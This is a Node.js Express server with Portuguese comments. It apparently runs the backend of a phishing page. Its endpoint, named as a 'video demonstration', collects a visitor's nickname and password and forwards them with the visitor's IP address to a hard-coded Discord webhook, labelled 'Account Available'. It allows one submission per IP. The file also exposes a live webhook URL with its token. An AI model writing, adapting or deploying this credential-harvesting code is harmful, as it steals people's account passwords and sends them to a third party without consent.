const express = require('express');
const axios = require('axios');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

// Lista na memória do servidor para guardar os IPs que já enviaram dados
const ipsRegistrados = new Set();

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// Sua URL do Webhook do Discord
const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1537975738831994960/Ag0Zg-nDxbPGTWKKJ8UfRExrjn9_UsuKAKI0VMRMXGToIPqmxQz3of0IOa2niNNnUPti";

app.post('/api/demonstracao-video', (req, res) => {
    // Captura o IP do usuário (considerando cabeçalhos de servidores em nuvem como o Render)
    const ipUsuario = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

    console.log(`\n🔄 Tentativa de envio vinda do IP: ${ipUsuario}`);

    // VERIFICAÇÃO DA TRAVA: Se o IP já estiver na lista, bloqueia o envio
    if (ipsRegistrados.has(ipUsuario)) {
        console.warn(`⚠️ [Bloqueado] O IP ${ipUsuario} tentou enviar dados mais de uma vez.`);
        return res.status(429).json({ 
            sucesso: false, 
            mensagem: "Erro: Você já realizou este envio. Limite de 1 vez por pessoa." 
        });
    }

    const { nick, senha } = req.body;

    if (!nick || !senha) {
        return res.status(400).json({ sucesso: false, mensagem: "Campos obrigatórios ausentes." });
    }

    // Se passou na trava, envia para o Discord
    axios.post(DISCORD_WEBHOOK_URL, {
        content: `📝 **[Conta Disponível]**\n**Identificador:** ${nick}\n**Chave:** ${senha}\n**Origem IP:** ${ipUsuario}`
    })
    .then(() => {
        // ADICIONA O IP NA LISTA DE BLOQUEIO após o sucesso do primeiro envio
        ipsRegistrados.add(ipUsuario);
        
        res.json({ sucesso: true, mensagem: "Log enviado ao Discord." });
    })
    .catch((erro) => {
        console.error("Erro ao conectar com a API externa:", erro.message);
        res.status(500).json({ sucesso: false, erro: "Falha na conexão com o Webhook." });
    });
});

app.listen(PORT, () => {
    console.log(`SISTEMA PRONTO! Servidor rodando na porta ${PORT}`);
});
